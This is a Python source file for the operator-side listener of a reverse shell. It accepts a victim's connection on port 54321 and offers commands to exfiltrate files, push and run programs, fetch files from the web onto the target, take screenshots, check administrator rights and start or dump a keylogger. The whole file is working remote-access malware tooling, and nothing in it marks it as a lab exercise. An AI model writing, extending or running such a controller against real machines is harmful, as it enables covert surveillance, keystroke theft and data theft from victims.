
#!/usr/bin/env python3
import socket
import json
import base64

HOST = "0.0.0.0"
PORT = 54321
count = 1


def reliable_send(data):
    json_data = json.dumps(data)
    target.sendall(json_data.encode("utf-8"))


def reliable_recv():
    json_data = ""
    while True:
        try:
            chunk = target.recv(1024)
            if not chunk:
                raise ConnectionError("Connection closed")
            json_data += chunk.decode("utf-8")
            return json.loads(json_data)
        except ValueError:
            continue


def print_help():
    help_options = (
        "download <path> --> Download a file from target\n"
        "upload <path>   --> Upload a file to target\n"
        "get <url>       --> Download file to target from any website\n"
        "start <path>    --> Start program on target\n"
        "screenshot      --> Take a screenshot of target monitor\n"
        "check           --> Check for administrator privileges\n"
        "keylog_start    --> Start keylogger on target\n"
        "keylog_dump     --> Retrieve keystrokes from target\n"
        "q               --> Exit the reverse shell"
    )
    print(help_options)


def shell():
    global count
    while True:
        try:
            command = input("*shell#~{}: ".format(ip))
        except (EOFError, KeyboardInterrupt):
            print("\nExiting shell.")
            break

        if command == "q":
            reliable_send(command)
            break

        if command == "help" or command == "-h":
            print_help()
            continue

        reliable_send(command)

        if command[:2] == "cd" and len(command) > 1:
            continue
        elif command[:8] == "download":
            with open(command[9:], "wb") as file:
                result = reliable_recv()
                file.write(base64.b64decode(result))
        elif command[:7] == "upload":
            try:
                with open(command[7:], "rb") as fin:
                    reliable_send(base64.b64encode(fin.read()).decode("utf-8"))
            except FileNotFoundError:
                reliable_send(base64.b64encode(b"Failed To Upload").decode("utf-8"))
        elif command[:10] == "screenshot":
            with open(f"screenshot{count}.png", "wb") as screen:
                image = reliable_recv()
                image_decode = base64.b64decode(image)
                if image_decode.startswith(b"[!!]"):
                    print(image_decode.decode("utf-8", errors="ignore"))
                else:
                    screen.write(image_decode)
                    count += 1
        elif command[:12] == "keylog_start":
            continue
        else:
            result = reliable_recv()
            print(result)


def server():
    global s
    global ip
    global target

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(1)
    print(f"Listening for incoming connections on {HOST}:{PORT}")
    target, ip = s.accept()
    print("Target connected!")


if __name__ == "__main__":
    server()
    shell()
    s.close()

